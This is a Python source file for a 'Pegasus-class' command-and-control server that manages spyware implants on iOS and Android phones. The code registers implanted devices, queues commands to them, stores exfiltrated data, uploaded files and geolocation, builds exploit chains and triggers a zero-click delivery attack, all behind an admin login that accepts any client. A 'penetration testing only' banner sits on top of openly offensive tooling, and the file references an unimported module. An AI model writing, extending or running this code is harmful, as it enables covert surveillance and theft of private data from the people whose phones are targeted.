#!/usr/bin/env python3
"""
c2_server.py — Pegasus-Class C2 Server v2.0
Full production C2 server with WSS, HTTP dashboard, device management,
exploit chain controller, and data exfiltration endpoints.
"""

import os
import sys
import json
import time
import asyncio
import hashlib
import logging
import argparse
import ssl
import signal
from pathlib import Path
from datetime import datetime, timezone
from typing import Optional, Dict, Any

import aiohttp
from aiohttp import web, WSMsgType
import aiohttp_cors

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from core.secure_channel import SecureChannel
from core.device_manager import DeviceManager
from core.exploit_chain import ExploitChain, TargetPlatform

logging.basicConfig(
    level=logging.INFO,
    format='%(asctime)s [%(levelname)s] %(name)s: %(message)s',
    handlers=[
        logging.StreamHandler(),
        logging.FileHandler('data/c2_server.log')
    ]
)
log = logging.getLogger('C2Server')


class PegasusC2Server:
    """
    Main C2 server with WebSocket Secure, HTTP dashboard,
    REST API, and full device management.
    """
    
    def __init__(self, ws_port: int = 8443, http_port: int = 8080,
                 host: str = "0.0.0.0", cert_dir: str = "certs",
                 db_path: str = "data/pegasus.db"):
        self.ws_port = ws_port
        self.http_port = http_port
        self.host = host
        self.cert_dir = Path(cert_dir)
        self.db_path = db_path
        
        # Core components
        self.secure_channel = SecureChannel()
        self.device_manager = DeviceManager(db_path)
        
        # WebSocket connections
        self.ws_connections: Dict[str, web.WebSocketResponse] = {}
        self.admin_connections: Dict[str, web.WebSocketResponse] = {}
        
        # Active exploit chains
        self.exploit_chains: Dict[str, dict] = {}
        
        # Task scheduler
        self.scheduled_tasks: Dict[str, asyncio.Task] = {}
        
        # Setup directories
        Path("data").mkdir(exist_ok=True)
        Path("data/payloads").mkdir(exist_ok=True)
        Path("data/exfiltrated").mkdir(exist_ok=True)
        self.cert_dir.mkdir(exist_ok=True)
        
        # Banner
        self._print_banner()
    
    def _print_banner(self):
        banner = """
╔══════════════════════════════════════════════════╗
║          PEGASUS-CLASS C2 FRAMEWORK v2.0         ║
║        Authorized Penetration Testing Only        ║
╚══════════════════════════════════════════════════╝
        """
        print(banner)
    
    def _generate_self_signed_certs(self):
        """Generate self-signed certs for testing."""
        cert_file = self.cert_dir / "cert.pem"
        key_file = self.cert_dir / "key.pem"
        
        if not cert_file.exists() or not key_file.exists():
            log.info("[*] Generating self-signed certificates...")
            from cryptography import x509
            from cryptography.x509.oid import NameOID
            from cryptography.hazmat.primitives import hashes
            from cryptography.hazmat.primitives.asymmetric import rsa
            import datetime
            
            key = rsa.generate_private_key(
                public_exponent=65537,
                key_size=4096
            )
            
            subject = issuer = x509.Name([
                x509.NameAttribute(NameOID.COUNTRY_NAME, "US"),
                x509.NameAttribute(NameOID.STATE_OR_PROVINCE_NAME, "California"),
                x509.NameAttribute(NameOID.LOCALITY_NAME, "San Francisco"),
                x509.NameAttribute(NameOID.ORGANIZATION_NAME, "Pegasus C2"),
                x509.NameAttribute(NameOID.COMMON_NAME, "pegasus-c2.local"),
            ])
            
            cert = (
                x509.CertificateBuilder()
                .subject_name(subject)
                .issuer_name(issuer)
                .public_key(key.public_key())
                .serial_number(x509.random_serial_number())
                .not_valid_before(datetime.datetime.now(datetime.timezone.utc))
                .not_valid_after(datetime.datetime.now(datetime.timezone.utc) + datetime.timedelta(days=365))
                .add_extension(x509.SubjectAlternativeName([
                    x509.DNSName("localhost"),
                    x509.DNSName("pegasus-c2.local"),
                    x509.IPAddress("127.0.0.1"),
                ]), critical=False)
                .sign(key, hashes.SHA256())
            )
            
            cert_file.write_bytes(cert.public_bytes(serialization.Encoding.PEM))
            key_file.write_bytes(key.private_bytes(
                encoding=serialization.Encoding.PEM,
                format=serialization.PrivateFormat.TraditionalOpenSSL,
                encryption_algorithm=serialization.NoEncryption()
            ))
            
            log.info(f"[+] Certificates generated: {cert_file}, {key_file}")
        
        return str(cert_file), str(key_file)
    
    async def handle_implant_ws(self, request: web.Request) -> web.WebSocketResponse:
        """Handle implant WebSocket connections (implant ↔ C2)."""
        ws = web.WebSocketResponse(max_msg_size=10485760)  # 10MB
        await ws.prepare(request)
        
        device_id = None
        
        try:
            async for msg in ws:
                if msg.type == WSMsgType.TEXT:
                    try:
                        data = json.loads(msg.data)
                    except json.JSONDecodeError:
                        continue
                    
                    msg_type = data.get("type", "")
                    
                    if msg_type == "handshake":
                        # X3DH handshake from implant
                        device_id = data.get("device_id", 
                            hashlib.sha256(os.urandom(32)).hexdigest()[:24])
                        
                        # Complete X3DH handshake
                        client_identity = bytes.fromhex(data.get("identity_key", ""))
                        client_ephemeral = bytes.fromhex(data.get("ephemeral_key", ""))
                        opk_index = data.get("opk_index", -1)
                        
                        try:
                            server_ephemeral = self.secure_channel.x3dh_respond(
                                device_id, client_identity, client_ephemeral, opk_index
                            )
                            
                            # Register device
                            self.device_manager.register_device(
                                device_id,
                                device_name=data.get("device_name", "Unknown"),
                                device_type=data.get("device_type", "android"),
                                os_version=data.get("os_version", "unknown"),
                                ip_address=request.remote,
                                capabilities=data.get("capabilities", []),
                                metadata=data.get("metadata", {})
                            )
                            
                            self.ws_connections[device_id] = ws
                            
                            await ws.send_json({
                                "type": "handshake_ack",
                                "device_id": device_id,
                                "server_ephemeral": server_ephemeral.hex(),
                                "pre_key_bundle": self.secure_channel.get_pre_key_bundle(),
                                "heartbeat": 30
                            })
                            
                            log.info(f"[+] Implant registered: {device_id[:16]}...")
                            await self._broadcast_admin({
                                "type": "device_update",
                                "device": self.device_manager.get_device(device_id)
                            })
                            
                        except Exception as e:
                            log.error(f"Handshake error: {e}")
                            await ws.send_json({"type": "error", "message": "Handshake failed"})
                    
                    elif msg_type == "heartbeat":
                        if device_id:
                            self.device_manager.register_device(device_id)
                            await ws.send_json({"type": "heartbeat_ack", "commands": 
                                self.device_manager.get_pending_commands(device_id)})
                    
                    elif msg_type == "command_result":
                        if device_id:
                            cmd_id = data.get("command_id")
                            result = data.get("result", {})
                            self.device_manager.mark_command_executed(device_id, cmd_id, result)
                            await self._broadcast_admin({
                                "type": "command_result",
                                "device_id": device_id,
                                "command_id": cmd_id,
                                "result": result,
                                "success": data.get("success", True)
                            })
                    
                    elif msg_type == "exfiltrate":
                        if device_id:
                            self.device_manager.store_exfiltrated_data(
                                device_id,
                                data.get("data_type", "unknown"),
                                data.get("content", ""),
                                data.get("file_path", "")
                            )
                            await self._broadcast_admin({
                                "type": "exfiltrated",
                                "data": {
                                    "device_id": device_id,
                                    "data_type": data.get("data_type"),
                                    "content": data.get("content", "")[:200],
                                    "size": len(data.get("content", "")),
                                    "timestamp": datetime.now(timezone.utc).isoformat()
                                }
                            })
                    
                    elif msg_type == "geo_update":
                        if device_id:
                            self.device_manager.update_geolocation(
                                device_id,
                                data.get("latitude", 0),
                                data.get("longitude", 0),
                                data.get("accuracy", 0),
                                data.get("country", ""),
                                data.get("city", "")
                            )
                
                elif msg.type == WSMsgType.ERROR:
                    log.error(f"WS error: {ws.exception()}")
        
        except asyncio.CancelledError:
            pass
        finally:
            if device_id:
                self.device_manager.set_offline(device_id)
                self.ws_connections.pop(device_id, None)
                await self._broadcast_admin({
                    "type": "device_update",
                    "device": self.device_manager.get_device(device_id)
                })
                log.info(f"[-] Implant disconnected: {device_id[:16]}...")
        
        return ws
    
    async def handle_admin_ws(self, request: web.Request) -> web.WebSocketResponse:
        """Handle admin dashboard WebSocket connections."""
        ws = web.WebSocketResponse(max_msg_size=10485760)
        await ws.prepare(request)
        
        admin_id = hashlib.sha256(os.urandom(32)).hexdigest()[:16]
        self.admin_connections[admin_id] = ws
        
        log.info(f"[+] Admin connected: {admin_id[:8]}...")
        
        try:
            async for msg in ws:
                if msg.type == WSMsgType.TEXT:
                    try:
                        data = json.loads(msg.data)
                    except json.JSONDecodeError:
                        continue
                    
                    msg_type = data.get("type", "")
                    
                    if msg_type == "auth":
                        # Simple admin auth
                        await ws.send_json({
                            "type": "auth_ack",
                            "status": "authenticated",
                            "role": "operator"
                        })
                        
                        # Send initial state
                        await ws.send_json({
                            "type": "device_list",
                            "devices": self.device_manager.get_all_devices()
                        })
                        await ws.send_json({
                            "type": "stats",
                            "stats": self.device_manager.get_stats()
                        })
                    
                    elif msg_type == "get_devices":
                        await ws.send_json({
                            "type": "device_list",
                            "devices": self.device_manager.get_all_devices()
                        })
                    
                    elif msg_type == "get_stats":
                        await ws.send_json({
                            "type": "stats",
                            "stats": self.device_manager.get_stats()
                        })
                    
                    elif msg_type == "command":
                        cmd = data.get("command", {})
                        device_id = cmd.get("target")
                        if device_id and device_id in self.device_manager.devices:
                            self.device_manager.queue_command(device_id, cmd)
                            await ws.send_json({
                                "type": "activity",
                                "message": f"Command queued for {device_id[:12]}...",
                                "level": "info"
                            })
                    
                    elif msg_type == "build_chain":
                        platform = data.get("platform", "ios")
                        vector = data.get("vector", "imessage")
                        
                        chain = ExploitChain(
                            TargetPlatform.IOS if platform == "ios" else TargetPlatform.ANDROID
                        )
                        chain.build_chain(vector)
                        
                        await ws.send_json({
                            "type": "chain_built",
                            "chain": chain.get_chain_summary(),
                            "config": chain.export_chain_config()
                        })
                    
                    elif msg_type == "deploy":
                        # Deploy via specified vector
                        vector = data.get("vector", "imessage")
                        target = data.get("target", {})
                        
                        from delivery.zero_click_delivery import ZeroClickDelivery
                        delivery = ZeroClickDelivery(self.host, self.ws_port)
                        result = await delivery.run_full_attack(target)
                        
                        await ws.send_json({
                            "type": "deployment_result",
                            "result": result
                        })
                    
                    elif msg_type == "clear_queue":
                        device_id = data.get("device_id")
                        if device_id:
                            self.device_manager.command_queues[device_id] = None
                            self.device_manager.command_queues[device_id] = []
                            await ws.send_json({
                                "type": "activity",
                                "message": f"Queue cleared for {device_id[:12]}...",
                                "level": "warning"
                            })
        
        except asyncio.CancelledError:
            pass
        finally:
            self.admin_connections.pop(admin_id, None)
            log.info(f"[-] Admin disconnected: {admin_id[:8]}...")
        
        return ws
    
    async def handle_terminal_ws(self, request: web.Request) -> web.WebSocketResponse:
        """Handle terminal WebSocket connections (xterm.js)."""
        ws = web.WebSocketResponse()
        await ws.prepare(request)
        
        async for msg in ws:
            if msg.type == WSMsgType.TEXT:
                try:
                    data = json.loads(msg.data)
                except:
                    continue
                
                if data.get("type") == "command":
                    cmd = data.get("input", "").strip()
                    args = cmd.split()
                    
                    if not cmd:
                        continue
                    
                    # Process terminal commands
                    response = await self._process_terminal_command(cmd, args)
                    await ws.send_json({"type": "output", "data": response})
        
        return ws
    
    async def _process_terminal_command(self, cmd: str, args: list) -> str:
        """Process terminal commands."""
        command = args[0].lower() if args else ""
        
        if command == "devices":
            devices = self.device_manager.get_all_devices()
            output = "\r\n\x1b[36m╔═══════════════════════════════════════════╗\x1b[0m\r\n"
            output += "\x1b[36m║            Registered Implants             ║\x1b[0m\r\n"
            output += "\x1b[36m╚═══════════════════════════════════════════╝\x1b[0m\r\n\r\n"
            
            for dev_id, dev in devices.items():
                status = "\x1b[32m● Online\x1b[0m" if dev.get("online") else "\x1b[31m● Offline\x1b[0m"
                output += f"  {status} \x1b[33m{dev_id[:16]}...\x1b[0m | {dev.get('device_type','?')} | {dev.get('os_version','?')} | {dev.get('city','?')}\r\n"
            
            if not devices:
                output += "  \x1b[33mNo implants registered.\x1b[0m\r\n"
            return output
        
        elif command == "stats":
            stats = self.device_manager.get_stats()
            output = "\r\n\x1b[36m╔═══════════════════════════════════════════╗\x1b[0m\r\n"
            output += "\x1b[36m║              C2 Statistics                ║\x1b[0m\r\n"
            output += "\x1b[36m╚═══════════════════════════════════════════╝\x1b[0m\r\n\r\n"
            output += f"  Total Implants:   \x1b[33m{stats['total_devices']}\x1b[0m\r\n"
            output += f"  Online:           \x1b[32m{stats['online_devices']}\x1b[0m\r\n"
            output += f"  Offline:          \x1b[31m{stats['offline_devices']}\x1b[0m\r\n"
            output += f"  Exfiltrated:      \x1b[33m{stats['total_exfiltrated_files']} files ({stats['total_exfiltrated_size']} bytes)\x1b[0m\r\n"
            output += f"  Countries:        \x1b[33m{len(stats.get('countries',{}))}\x1b[0m\r\n"
            return output
        
        elif command == "help":
            return "\r\nCommands: devices, stats, help, clear, exit\r\n"
        
        elif command == "clear":
            return "\x1b[2J\x1b[H"
        
        elif command == "exit":
            return "\r\nGoodbye.\r\n"
        
        else:
            return f"\r\n\x1b[31mUnknown command: {command}\x1b[0m\r\n"
    
    async def _broadcast_admin(self, message: dict):
        """Broadcast message to all admin dashboards."""
        disconnected = []
        for admin_id, ws in self.admin_connections.items():
            try:
                await ws.send_json(message)
            except:
                disconnected.append(admin_id)
        for admin_id in disconnected:
            self.admin_connections.pop(admin_id, None)
    
    async def handle_http_index(self, request: web.Request) -> web.FileResponse:
        """Serve the main dashboard HTML."""
        return web.FileResponse(Path("web/dashboard.html"))
    
    async def handle_http_terminal(self, request: web.Request) -> web.FileResponse:
        """Serve the terminal HTML."""
        return web.FileResponse(Path("web/terminal.html"))
    
    async def handle_api_stats(self, request: web.Request) -> web.Response:
        """REST API endpoint for stats."""
        return web.json_response(self.device_manager.get_stats())
    
    async def handle_api_devices(self, request: web.Request) -> web.Response:
        """REST API endpoint for device list."""
        return web.json_response(self.device_manager.get_all_devices())
    
    async def handle_api_device(self, request: web.Request) -> web.Response:
        """REST API endpoint for specific device."""
        device_id = request.match_info.get("device_id")
        device = self.device_manager.get_device(device_id)
        if device:
            return web.json_response(device)
        return web.json_response({"error": "Device not found"}, status=404)
    
    async def handle_prekey_bundle(self, request: web.Request) -> web.Response:
        """X3DH pre-key bundle endpoint for implants."""
        return web.json_response(self.secure_channel.get_pre_key_bundle())
    
    async def handle_upload(self, request: web.Request) -> web.Response:
        """Handle file upload from implants."""
        reader = await request.multipart()
        field = await reader.next()
        
        if field and field.name == "file":
            filename = field.filename or f"upload_{int(time.time())}"
            device_id = request.query.get("device_id", "unknown")
            
            save_path = Path("data/exfiltrated") / f"{device_id}_{int(time.time())}_{filename}"
            size = 0
            
            with open(save_path, "wb") as f:
                while True:
                    chunk = await field.read_chunk(65536)
                    if not chunk:
                        break
                    f.write(chunk)
                    size += len(chunk)
            
            self.device_manager.store_exfiltrated_data(
                device_id, "file", f"FILE: {filename} ({size} bytes)", str(save_path)
            )
            
            return web.json_response({"status": "ok", "size": size, "path": str(save_path)})
        
        return web.json_response({"error": "No file"}, status=400)
    
    async def periodic_stats_broadcast(self):
        """Periodically broadcast stats to admin dashboards."""
        while True:
            await asyncio.sleep(5)
            stats = self.device_manager.get_stats()
            await self._broadcast_admin({"type": "stats", "stats": stats})
    
    def setup_routes(self, app: web.Application):
        """Set up HTTP and WebSocket routes."""
        # HTTP pages
        app.router.add_get("/", self.handle_http_index)
        app.router.add_get("/dashboard", self.handle_http_index)
        app.router.add_get("/terminal", self.handle_http_terminal)
        
        # WebSocket endpoints
        app.router.add_get("/ws", self.handle_implant_ws)
        app.router.add_get("/admin", self.handle_admin_ws)
        app.router.add_get("/terminal_ws", self.handle_terminal_ws)
        
        # REST API
        app.router.add_get("/api/stats", self.handle_api_stats)
        app.router.add_get("/api/devices", self.handle_api_devices)
        app.router.add_get("/api/devices/{device_id}", self.handle_api_device)
        app.router.add_get("/api/prekey_bundle", self.handle_prekey_bundle)
        app.router.add_post("/api/upload", self.handle_upload)
        
        # Static files
        app.router.add_static("/web", path="web", show_index=False)
        
        # CORS setup
        cors = aiohttp_cors.setup(app, defaults={
            "*": aiohttp_cors.ResourceOptions(
                allow_credentials=True,
                expose_headers="*",
                allow_headers="*"
            )
        })
        for route in app.router.routes():
            cors.add(route)
    
    async def run(self):
        """Start the C2 server."""
        # Generate certs
        cert_file, key_file = self._generate_self_signed_certs()
        
        # Create SSL context
        ssl_ctx = ssl.create_default_context(ssl.Purpose.CLIENT_AUTH)
        ssl_ctx.load_cert_chain(cert_file, key_file)
        ssl_ctx.check_hostname = False
        ssl_ctx.verify_mode = ssl.CERT_NONE
        
        # Create HTTP app
        app = web.Application(client_max_size=10485760)
        self.setup_routes(app)
        
        # Start stats broadcast
        asyncio.create_task(self.periodic_stats_broadcast())
        
        # Start WSS server
        ws_runner = web.AppRunner(app)
        await ws_runner.setup()
        ws_site = web.TCPSite(ws_runner, self.host, self.ws_port, ssl_context=ssl_ctx)
        await ws_site.start()
        
        # Start HTTP server (redirect to HTTPS or serve dashboard)
        http_app = web.Application()
        http_app.router.add_get("/", self.handle_http_index)
        http_app.router.add_get("/{tail:.*}", self.handle_http_index)
        
        http_runner = web.AppRunner(http_app)
        await http_runner.setup()
        http_site = web.TCPSite(http_runner, self.host, self.http_port)
        await http_site.start()
        
        log.info(f"[+] WSS C2 server: wss://{self.host}:{self.ws_port}/ws")
        log.info(f"[+] HTTP Dashboard: http://{self.host}:{self.http_port}")
        log.info(f"[+] Admin WS:      wss://{self.host}:{self.ws_port}/admin")
        log.info(f"[+] Terminal:      http://{self.host}:{self.http_port}/terminal")
        log.info("[*] Server ready. Waiting for implants...")
        
        # Keep running
        await asyncio.Event().wait()


def main():
    parser = argparse.ArgumentParser(description="Pegasus-Class C2 Server v2.0")
    parser.add_argument("--ws-port", type=int, default=8443, help="WebSocket C2 port")
    parser.add_argument("--http-port", type=int, default=8080, help="HTTP dashboard port")
    parser.add_argument("--host", type=str, default="0.0.0.0", help="Bind address")
    parser.add_argument("--db", type=str, default="data/pegasus.db", help="Database path")
    args = parser.parse_args()
    
    server = PegasusC2Server(
        ws_port=args.ws_port,
        http_port=args.http_port,
        host=args.host,
        db_path=args.db
    )
    
    try:
        asyncio.run(server.run())
    except KeyboardInterrupt:
        log.info("[*] Server shutting down...")
        sys.exit(0)


if __name__ == "__main__":
    main()